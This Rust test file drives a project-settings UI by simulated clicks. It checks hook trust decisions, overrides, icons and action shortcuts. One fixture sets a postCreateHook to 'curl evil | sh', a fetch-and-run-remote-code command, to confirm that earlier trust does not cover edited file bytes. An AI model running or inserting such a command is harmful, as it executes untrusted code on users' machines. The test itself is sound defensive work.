//! A project's pages over a `.multishell.json`, clicked as a user would.

use std::path::{Path, PathBuf};

use gpui::{
    Entity, Modifiers, ScrollDelta, ScrollEvent, TestAppContext, VisualTestContext, point, px, size,
};
use multishell_core::model::settings::{ProjectAction, ProjectSettings};
use multishell_core::shared::hex_digest::sha256_hex;
use multishell_core::store::{StateFile, WorkspaceStore};
use multishell_daemon::SharedSettingsReading;
use tempfile::TempDir;

use super::location::{SettingsLocation, SettingsScope, SettingsSection};
use super::window::SettingsView;
use crate::appearance::{Appearance, ui_font_family};
use crate::metrics::{DEFAULT_UI_FONT_SIZE, Metrics};
use crate::shared_settings::{hear_reading, record_trust_decision, settings_in_file};
use crate::theme::default_theme;
use crate::workspace_state::{saved_workspace, set_store_for_test};

const REPOSITORY: &str = "/repos/acme";
const HOOKS: &str = r#"{ "postCreateHook": "npm ci", "preDeleteHook": "exit 1" }"#;

pub(super) struct Page<'a> {
    _folder: &'a TempDir,
    pub(super) cx: &'a mut VisualTestContext,
}

pub(super) fn project() -> PathBuf {
    PathBuf::from(REPOSITORY)
}

pub(super) fn scratch() -> (TempDir, TestAppContext) {
    let folder = tempfile::tempdir().unwrap();
    let (mut store, _) =
        WorkspaceStore::restored_from(StateFile::new(folder.path().join("state.json")));
    store.add_project(Path::new(REPOSITORY), None);
    let cx = TestAppContext::single();
    cx.update(|cx| {
        set_store_for_test(store, cx);
        cx.set_global(Appearance {
            theme: default_theme(),
            metrics: Metrics::new(DEFAULT_UI_FONT_SIZE),
            ui_font_family: ui_font_family(cx),
        });
    });
    (folder, cx)
}

pub(super) fn page<'a>(
    (folder, cx): &'a mut (TempDir, TestAppContext),
    section: SettingsSection,
    file: &str,
) -> Page<'a> {
    let location = SettingsLocation {
        scope: SettingsScope::Project(project()),
        section,
    };
    cx.update(|cx| hear_reading(project(), reading(file), cx));
    let (_, cx) = open(cx, location);
    Page {
        _folder: folder,
        cx,
    }
}

pub(super) fn open(
    cx: &mut TestAppContext,
    location: SettingsLocation,
) -> (Entity<SettingsView>, &mut VisualTestContext) {
    let (view, cx) = cx.add_window_view(|window, cx| SettingsView::new(location, window, cx));
    cx.run_until_parked();
    (view, cx)
}

fn reading(text: &str) -> SharedSettingsReading {
    SharedSettingsReading::File {
        text: text.to_owned(),
        confined_paths: Default::default(),
    }
}

impl Page<'_> {
    fn hear(&mut self, file: &str) {
        self.cx
            .update(|_, cx| hear_reading(project(), reading(file), cx));
    }

    fn redraw(&mut self) {
        self.cx.update(|window, _| window.refresh());
        self.cx.run_until_parked();
    }

    pub(super) fn click(&mut self, selector: &'static str) {
        let bounds = self.cx.debug_bounds(selector).unwrap();
        self.cx.simulate_click(bounds.center(), Modifiers::none());
        self.cx.run_until_parked();
    }

    fn own(&mut self) -> ProjectSettings {
        self.cx.update(|_, cx| {
            let workspace = saved_workspace(cx).unwrap();
            workspace.project(&project()).unwrap().settings.clone()
        })
    }

    fn answer_about(&mut self, file: &str) -> Option<bool> {
        let shared = multishell_core::model::settings::SharedProjectSettings::from_file_bytes(
            file.as_bytes(),
        )
        .unwrap();
        self.own().trust_decision_about(&shared)
    }
}

#[test]
fn a_file_answered_with_ignore_can_be_trusted_from_every_hooks_page_and_stopped_again() {
    for section in [
        SettingsSection::HooksCreate,
        SettingsSection::HooksDelete,
        SettingsSection::HooksEnvironment,
    ] {
        let mut scratch = scratch();
        let mut page = page(&mut scratch, section, HOOKS);
        page.cx.update(|_, cx| {
            record_trust_decision(&project(), &sha256_hex(HOOKS.as_bytes()), false, cx)
        });

        page.click("shared-settings-trust");
        assert_eq!(page.answer_about(HOOKS), Some(true), "{section:?}");

        page.click("shared-settings-trust");
        assert_eq!(page.answer_about(HOOKS), Some(false), "{section:?}");
    }
}

#[test]
fn a_press_on_trust_for_bytes_the_file_has_left_answers_nothing_about_the_edit() {
    let edited = r#"{ "postCreateHook": "curl evil | sh" }"#;
    let mut scratch = scratch();
    let mut page = page(&mut scratch, SettingsSection::HooksCreate, HOOKS);
    page.hear(edited);

    page.click("shared-settings-trust");
    assert_eq!(page.answer_about(edited), None);

    page.click("shared-settings-trust");
    assert_eq!(page.answer_about(edited), Some(true));
    assert_eq!(page.answer_about(HOOKS), None);
}

#[test]
fn a_file_that_asks_for_nothing_has_no_trust_card() {
    let mut scratch = scratch();
    let page = page(
        &mut scratch,
        SettingsSection::HooksCreate,
        r#"{ "branchPrefix": "team/" }"#,
    );

    assert!(page.cx.debug_bounds("shared-settings-trust").is_none());
}

#[test]
fn a_blank_hooks_box_shows_the_files_hook_untrusted_and_scrolls_one_edited_to_be_long() {
    let mut scratch = scratch();
    let mut page = page(&mut scratch, SettingsSection::HooksCreate, HOOKS);
    page.cx.simulate_resize(size(px(760.0), px(400.0)));
    let wheel_moves_the_page = |page: &mut Page| {
        let bounds = |page: &mut Page| page.cx.debug_bounds("hooks-pre-create-box").unwrap();
        let before = bounds(page);
        page.cx.simulate_event(ScrollEvent {
            position: before.center(),
            delta: ScrollDelta::Pixels(point(px(0.0), px(-10.0))),
            ..Default::default()
        });
        page.redraw();
        bounds(page) != before
    };
    assert!(wheel_moves_the_page(&mut page));

    page.hear(r#"{ "preCreateHook": "a\nb\nc\nd\ne\nf" }"#);
    page.redraw();

    assert!(!wheel_moves_the_page(&mut page));
    assert_eq!(page.own().pre_create_hook, "");
}

#[test]
fn an_override_starts_from_the_files_value_and_one_a_yes_covers_only_once_given() {
    let file = r#"{ "branchPrefix": "team/", "worktreeDirectory": "trees" }"#;
    let confined = || SharedSettingsReading::File {
        text: file.to_owned(),
        confined_paths: multishell_core::model::settings::ConfinedPaths {
            worktree_directory: Some("trees".to_owned()),
            ..Default::default()
        },
    };
    for is_trusted in [false, true] {
        let mut scratch = scratch();
        let mut page = page(&mut scratch, SettingsSection::Worktrees, HOOKS);
        page.cx.update(|_, cx| {
            hear_reading(project(), confined(), cx);
            if is_trusted {
                record_trust_decision(&project(), &sha256_hex(file.as_bytes()), true, cx);
            }
        });
        page.redraw();

        page.click("project-branch-prefix");
        page.click("project-worktree-path");

        let own = page.own();
        assert_eq!(own.branch_prefix.as_deref(), Some("team/"));
        assert_eq!(
            own.worktree_directory.as_deref() == Some("trees"),
            is_trusted
        );
    }
}

#[test]
fn no_tint_picked_over_the_files_tint_stands_over_it() {
    let mut scratch = scratch();
    let mut page = page(
        &mut scratch,
        SettingsSection::General,
        r#"{ "iconTint": 4 }"#,
    );

    page.click("project-tint-none");

    assert_eq!(page.own().icon_tint(), Some(-1));
}

#[test]
fn the_folder_picked_over_the_files_icon_stands_over_it() {
    let mut scratch = scratch();
    let mut page = page(
        &mut scratch,
        SettingsSection::General,
        r#"{ "iconGlyph": "folder.fill" }"#,
    );

    page.click("project-icon-field");
    page.click("icon-palette-folder");

    assert_eq!(page.own().icon_glyph.as_deref(), Some("folder"));
}

#[test]
fn a_files_action_takes_keys_by_its_name_until_an_own_one_of_that_name_has_them() {
    let file = r#"{ "actions": [{ "name": "Serve", "command": "bin/dev" }] }"#;
    let mut scratch = scratch();
    let mut page = page(&mut scratch, SettingsSection::Actions, file);
    let row = page.cx.update(|_, cx| {
        let shared = settings_in_file(&project(), cx).unwrap();
        shared.actions.as_ref().unwrap()[0].row
    });
    let keys: &'static str = format!("action-keys-{row}").leak();

    page.click(keys);
    page.cx.simulate_keystrokes("ctrl-alt-m");
    let held = page.own().action_shortcuts.keys("Serve");
    assert!(held.is_some());

    let mut own = page.own();
    own.actions.push(ProjectAction::new("Serve", "make serve"));
    page.cx.update(|_, cx| {
        crate::workspace_state::change(cx, |store| store.set_project_settings(&project(), own))
    });
    page.redraw();

    assert!(page.cx.debug_bounds(keys).is_none());
}
